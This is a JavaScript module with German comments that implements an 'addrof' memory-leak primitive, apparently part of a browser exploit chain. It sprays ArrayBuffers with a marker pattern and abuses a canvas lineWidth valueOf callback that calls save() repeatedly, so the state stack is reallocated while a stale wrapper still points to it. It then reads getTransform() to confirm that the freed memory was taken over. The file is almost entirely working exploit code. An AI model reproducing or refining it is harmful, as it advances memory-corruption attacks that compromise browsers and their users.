window.KerlapseAddrof = {
    // Versucht, die Adresse eines Objekts über den State-Stack Realloc zu leaken
    leakAddress: async function(staleWrapper) {
        window.addLog('info', '[Addrof] Starte State-Stack Realloc Leak...');

        // 1. Speicher mit einem bekannten Muster fluten (ArrayBuffer)
        let spray = [];
        for(let i = 0; i < 1000; i++) {
            let ab = new ArrayBuffer(768);
            let dv = new Float64Array(ab);
            for(let j = 0; j < dv.length; j++) dv[j] = 1337.1337 + i + (j*0.001);
            spray.push(ab);
        }

        // 2. Den `valueOf`-Trick aus p555 anwenden, um den State-Stack zu vergrößern
        // Wir triggern einen Realloc, während wir im Setter sind.
        try {
            staleWrapper.lineWidth = {
                valueOf: function() {
                    // Wir rufen save() auf, um den Stack zu vergrößern
                    for(let k=0; k<128; k++) {
                        try { staleWrapper.save(); } catch(e) {}
                    }
                    // Jetzt ist der alte State-Stack freigegeben.
                    // Unser AB-Spray hat hoffentlich den Slot übernommen.
                    return 42.4242;
                }
            };
        } catch(e) {}

        // 3. Prüfen, ob der staleWrapper jetzt auf unseren AB-Spray zeigt
        try {
            let m = staleWrapper.getTransform();
            if (Math.abs(m.a - 1337.1337) < 0.1) {
                window.addLog('ok', '[Addrof] JACKPOT! AB-Spray hat den State-Stack übernommen.');
                return true;
            }
        } catch(e) {}
        
        window.addLog('warn', '[Addrof] State-Stack Leak fehlgeschlagen. (Erwartet, wenn Layout nicht 100% passt).');
        return false;
    }
};
